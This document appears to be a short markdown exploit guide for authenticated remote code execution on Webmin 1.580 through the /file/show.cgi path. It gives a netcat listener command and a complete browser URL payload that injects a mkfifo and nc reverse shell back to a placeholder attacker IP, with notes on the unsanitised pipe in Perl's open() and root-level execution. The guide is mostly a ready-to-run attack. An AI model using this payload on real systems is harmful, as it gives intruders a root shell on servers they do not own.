Markdown
# Webmin 1.580 RCE Execution Guide

Quick reference for executing authenticated Remote Code Execution (RCE) on Webmin 1.580 via the `/file/show.cgi` component.

---

## 1. Attack Machine (Listener)

Run this command on your local machine to catch the incoming connection before executing the payload:

```bash
rlwrap nc -lnvp 4444
````
2. Target Exploit Payload
Paste the following URL directly into your browser's address bar (ensure you are already logged into the Webmin dashboard first):

````Plaintext
http://127.0.0.1:10001/file/show.cgi/bin/sysinfo.cgi|rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <YOUR_ATTACK_IP> 4444 >/tmp/f|
````
<img width="1388" height="514" alt="Screenshot 2026-05-25 220641" src="https://github.com/user-attachments/assets/c46e67a0-8cf9-483f-b0bd-f14d68ec957f" />

Note: Remember to replace <YOUR_ATTACK_IP> with your actual local or tunnel IP address, ALSO IP and PORT of the target.
<img width="573" height="160" alt="Screenshot 2026-05-25 220708" src="https://github.com/user-attachments/assets/707d3447-be00-49b7-98d5-23b0a8bc933a" />

Context & Details
Vulnerability: Insufficient sanitization of inline path information passed to Perl's internal open() function in /file/show.cgi. Appending the pipe character (|) allows arbitrary command execution with root privileges.

Authentication: This requires an active session. The browser automatically handles authentication by sending your active session cookies when you submit the URL payload.

Expected Behavior: After pressing Enter, the browser tab will spin and appear to hang indefinitely. This confirms the server thread has been successfully hijacked to maintain the interactive shell session.
